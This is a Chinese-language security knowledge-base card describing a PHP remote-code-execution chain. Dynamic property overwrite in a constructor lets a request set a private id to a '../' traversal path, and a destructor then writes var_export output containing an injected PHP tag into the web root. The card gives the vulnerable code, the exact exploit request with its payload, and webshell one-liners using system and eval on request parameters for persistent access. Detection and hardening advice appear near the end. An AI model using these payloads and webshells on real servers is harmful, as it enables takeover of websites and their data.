---
id: web-php-rce-property-overwrite-destruct-var-export-traversal-php-tag-getshell
title: PHP 构造器 $this->$field 动态属性覆盖含 private 的 id + 析构 file_put_contents：id=../ 穿越出 /tmp 写 webroot，var_export 文本无 <?php 头、值内嵌 <?php ... ?> 访问即执行 getshell
type: scenario
domain: web
path: web/php/rce
technique: property-overwrite-destruct-var-export-traversal-php-tag-exec
tags:
- php
- rce
- file-write
- property-overwrite
- destruct
- var-export
- path-traversal
- php-tag-injection
- webshell
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1418
  verified_at: '2026-12-20T10:29:37+08:00'
  notes: 已对照原文代码截图与利用截图核对：构造器动态属性覆盖（含 private id）、__destruct 拼接 EXTERNAL_DIRECTORY 路径、id=../ 穿越写 webroot 及值内嵌 PHP 标签访问执行 phpinfo 均有原文依据；未独立复现。
url: /docs/web/php/rce/web-php-rce-property-overwrite-destruct-var-export-traversal-php-tag-getshell/
draft: false
kb_aliases:
- PHP 动态属性覆盖写文件 getshell
- $this->$field 覆盖私有属性 id
- __destruct file_put_contents 路径穿越
- var_export 导出文本内嵌 PHP 标签执行
- var_export 写 webshell
- 析构函数任意文件写入
---

## 一句话结论

构造函数用 `foreach ($input as $field => $count) { $this->$field = $count++; }` 把请求参数键名当属性名赋值（含 private），析构函数再执行 `file_put_contents(self::EXTERNAL_DIRECTORY . $this->id, var_export(get_object_vars($this), true))`：传 `id=../var/www/html/shell.php` 即可用 `../` 走出 `/tmp/` 把文件写到 Web 根；而 `var_export` 的输出以 `array (` 开头、没有 `<?php` 前缀，落盘为 `.php` 后整体按 HTML 输出，属性值里内嵌的 `<?php phpinfo();?>` 仍会被 PHP 解析执行——访问写出的文件即 getshell（原文截图确认 phpinfo 执行）。

## 原理

- **属性名可控的动态赋值**：`$this->$field = $count++` 中 `$field` 是用户数组（`$_GET`）的键名，`$this->$field` 动态选择对象属性；赋值语句写在类内部作用域，private 的 `$id`（原本 `rand(1,1000)`）同样可被覆盖，传入的新键（如 `shell`）还会成为动态属性并被 `get_object_vars()` 一并导出。`$count++` 是后自增，写入的是原值。
- **路径穿越**：析构时路径为 `self::EXTERNAL_DIRECTORY . $this->id`，`EXTERNAL_DIRECTORY = '/tmp/'`；`id=../var/www/html/shell.php` 拼出 `/tmp/../var/www/html/shell.php`，即 `/var/www/html/shell.php`。代码未做 `basename()`/`realpath()`/前缀校验，`../` 直接穿越出固定目录。
- **var_export 文本被当 HTML 中嵌 PHP 执行**：`var_export(get_object_vars($this), true)` 返回的是 `array ( ... )` 形式的代码文本，**开头没有 `<?php`**。写入 `.php` 文件后被请求时，PHP 从 HTML 模式开始，把 `array ( ... )` 原样输出；遇到属性值里出现的 `<?php ... ?>` 才切入 PHP 模式执行，`?>` 之后又回到 HTML。`var_export` 对字符串只转义 `'`、`\` 与 NUL，不转义 `<`、`?`，因此值 `',)%0a<?php phpinfo();?>//` 落盘后为 `'shell' => '\',)` + 换行 + `<?php phpinfo();?>//'`，其中 `<?php phpinfo();?>` 原样保留并执行。原文载荷里的 `',)%0a` 与 `//` 只是让回显的数组文本恰好显示到 `'shell' => '\',)` 为止，对执行并非必需（值中只要有 PHP 标签即可）。
- **完整链路**：`id` 决定写到哪（`../` 穿越到 Web 根），其他任意键的值决定文件里出现什么 PHP 标签；析构函数在请求结束时触发，一次请求同时完成“任意路径写入 + 代码注入”。

## 触发条件

- 类把用户输入数组遍历赋给 `$this->属性`（`$this->$k = ...`），随后在 `__destruct`（或 `__wakeup`/普通方法）用该属性拼路径写文件。
- 路径 = 固定目录 . 用户可控属性（`file_put_contents`/`fwrite`），未对 `../` 或绝对路径做 basename/realpath 校验。
- 写入内容来自 `var_export`（或任何不带 `<?php` 头的序列化文本）且其中包含攻击者可控的字符串值。
- 固定目录可写，且通过 `../` 能到达 Web 可访问目录（同文件系统）。
- Web 服务器会对写出的 `.php` 文件解析 PHP。

## 利用步骤

1. 审计入口 `new Carrot($_GET)`：构造器 `foreach ($input as $field => $count) { $this->$field = $count++; }`；析构 `file_put_contents(self::EXTERNAL_DIRECTORY . $this->id, var_export(get_object_vars($this), true));`。
2. 用 `id=../var/www/html/shell.php` 覆盖私有 `$this->id` 为相对穿越路径，再附加一个带 PHP 标签的属性，如 `shell=',)%0a<?php phpinfo();?>//`。
3. 请求结束对象析构，`/tmp/../var/www/html/shell.php` 被写入 var_export 文本（原文截图：`array ( 'id' => '../var/www/html/shell.php', 'lost' => 0, 'bought' => 0, 'shell' => '\',)` 换行 `<?php phpinfo();?>//',` 换行 `)`）。
4. 访问 `http://target/shell.php`：页面先以纯文本显示 `array (...)` 片段，随后 phpinfo 执行（原文环境 PHP 5.6.26-1）。
5. 把值换成 `<?php system($_POST[1]);?>` 或一句话木马即得可持续 webshell；也可只写 `<?php eval($_REQUEST[1]);?>`。

## PoC

漏洞代码（原文）：

```php
class Carrot {
    const EXTERNAL_DIRECTORY = '/tmp/';
    private $id;
    private $lost = 0;
    private $bought = 0;

    public function __construct($input) {
        $this->id = rand(1, 1000);
        foreach ($input as $field => $count) {
            $this->$field = $count++;
        }
    }

    public function __destruct() {
        file_put_contents(
            self::EXTERNAL_DIRECTORY . $this->id,
            var_export(get_object_vars($this), true)
        );
    }
}
$carrot = new Carrot($_GET);
```

利用请求（原文载荷）：

```http
GET /demo.php?id=../var/www/html/shell.php&shell=',)%0a<?php phpinfo();?>// HTTP/1.1
Host: target
```

写入文件的最终内容（原文截图）：

```text
array (
  'id' => '../var/www/html/shell.php',
  'lost' => 0,
  'bought' => 0,
  'shell' => '\',)
<?php phpinfo();?>//',
)
```

访问 `GET /shell.php`：先输出 `array (...)` 文本，随后执行 `phpinfo()`。

## 变体与关联

- 同一代码底座的既有卡 [[web-php-rce-property-overwrite-destruct-var-export-file-write]]：只写到“动态属性覆盖 + 析构 var_export 写入 `/tmp/` + 可控文件名”的任意文件写入原语（confidence medium，PoC 为 `id=shell.php&shell=',)%0a//` 仅落盘 `/tmp`、内容未执行），并把机制描述为“改变导出文本结构/注释尾部”。本卡补全并修正为完整 getshell：`id=../` 相对穿越出固定目录写进 Web 根；`var_export` 文本无 `<?php` 头按 HTML 输出、值内嵌 `<?php ... ?>` 被解析执行（有 phpinfo 截图）。触发条件（需要 `../` 可穿越）与 PoC（含 `<?php phpinfo();?>` 的 URL）明显不同，属同源代码的完整利用变体。
- 关联 [[web-php-rce-member-integrate-sync-ignorelist-username-log-webshell]]：同一机制的另一种载体——`var_export` 生成的数组文本写入 `.php` 文件，值里嵌 PHP 标签、访问即执行；该卡靠 `/*` 吞掉收尾，本卡因文件整体是 HTML 模式而无需闭合或注释。
- 关联 [[web-php-rce-var-export-stripslashes-config-injection]]、[[web-php-rce-74cms-site-domain-config-var-export-injection]]：另一类 `var_export` 配置注入（`stripslashes` 撤销转义 / 闭合单引号，配置文件带 `<?php return` 头）。本卡不依赖转义反转，依赖的是“落盘文本没有 `<?php` 头、处于 HTML 模式”。
- 变体：内容源换成 `print_r`/`json_encode`/`serialize` 等同样不含 `<?php` 头的文本时也成立；值里用短标签 `<?=` 依赖 `short_open_tag`，普通 `<?php` 不依赖。
- 变体：写目标为绝对路径时拼接结果仍是 `/tmp//abs/...`（无效），需用 `../` 相对穿越或写多级 `../`；若 `EXTERNAL_DIRECTORY` 本身就在 Web 根内则无需穿越。
- 边界：对 `$field` 做白名单、对 `$this->id` 做 `basename()`/固定白名单、写入目录禁止执行 PHP 或不可写、对写入内容过滤 `<?`、`open_basedir` 限制跨目录，均可阻断本链。

## 检测与防御

- 检测：源码审计搜索 `$this->$` 形式的动态属性赋值，以及 `__destruct`/`__wakeup` 中的 `file_put_contents`/`fwrite`/`var_export` 组合；Web 访问日志中出现以 `array (` 开头且含 `<?php` 的新 .php 文件被请求（文件内容特征）；请求参数含 `../` 与 `<?php` 同时出现。
- 防御：构造器不要用用户数组键名直接当属性名（`in_array($field, $allowed, true)` 白名单或显式参数）；写文件路径不接受用户值，必须时用 `basename()` 与固定目录，并对 `realpath()` 做前缀校验；序列化/导出内容不要写成 `.php`，或落盘前过滤 `<?`；临时/缓存目录禁止 PHP 解析（`php_flag engine off` / 服务器规则），`open_basedir` 限制越界。
- 根因：用户输入同时进入“对象属性名（决定写入路径）”和“写入内容（可含 PHP 标签）”，而目标文件又是可执行的 PHP 扩展名。
